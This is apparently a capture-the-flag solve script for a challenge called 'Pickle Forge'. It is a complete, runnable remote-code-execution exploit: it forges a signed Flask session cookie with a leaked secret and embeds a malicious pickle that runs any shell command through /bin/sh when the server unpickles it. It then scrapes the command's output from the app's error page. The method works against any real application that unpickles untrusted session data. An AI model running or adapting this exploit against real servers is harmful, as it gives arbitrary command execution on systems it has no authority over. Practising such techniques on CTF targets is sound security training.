#!/usr/bin/env python3
"""
Pickle Forge - standalone RCE exploit.

Usage:  python3 solve.py '<shell command>'
Example: python3 solve.py 'cat /flag.txt'

Vulnerability chain:
  1. The Flask secret key is the SSO client secret that sits inside the
     pickled OAuthFlow object in the session cookie.
  2. /login/callback unpickles the serialized flow BEFORE checking its type.
  3. We forge a signed session whose flow is a malicious pickle; the app's
     error message reflects the __reduce__ return value back to us.
"""
import sys
import pickle
import subprocess
import re
import requests
from flask import Flask
from flask.sessions import SecureCookieSessionInterface
from bs4 import BeautifulSoup

BASE = "https://misc-pickleforge.challenges.bsides.shellmates.club"
SECRET = "ashcombe-sso-client-secret-7f3d9a2c"
STATE = "IIIIIIIIIIIIIIII"

app = Flask(__name__)
app.secret_key = SECRET
SER = SecureCookieSessionInterface().get_signing_serializer(app)


def make_cookie(session):
    return SER.dumps(session)


class R:
    """On unpickle, run cmd and RETURN its output (bytes)."""
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return (subprocess.check_output, (["/bin/sh", "-c", self.cmd],))


def run(cmd):
    sess = {
        "_permanent": True,
        "am_sso_csrf_token": STATE,
        "am_sso_flow_" + STATE: pickle.dumps(R(cmd)),  # real bytes object
    }
    cookie = make_cookie(sess)
    r = requests.get(
        BASE + "/login/callback",
        params={"code": "x", "state": STATE},
        cookies={"session": cookie},
        timeout=30,
        allow_redirects=False,
    )
    txt = BeautifulSoup(r.text, "html.parser").get_text(" ", strip=True)
    m = re.search(r"unexpected oauth flow object: (.*?) Return to the museum", txt, re.S)
    if not m:
        return ("NO MATCH: " + txt[:500]).encode()
    val = m.group(1)
    try:
        return eval(val, {"__builtins__": {}})  # val looks like b'...'
    except Exception:
        return val.encode()


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "cat /flag.txt"
    sys.stdout.buffer.write(run(cmd))
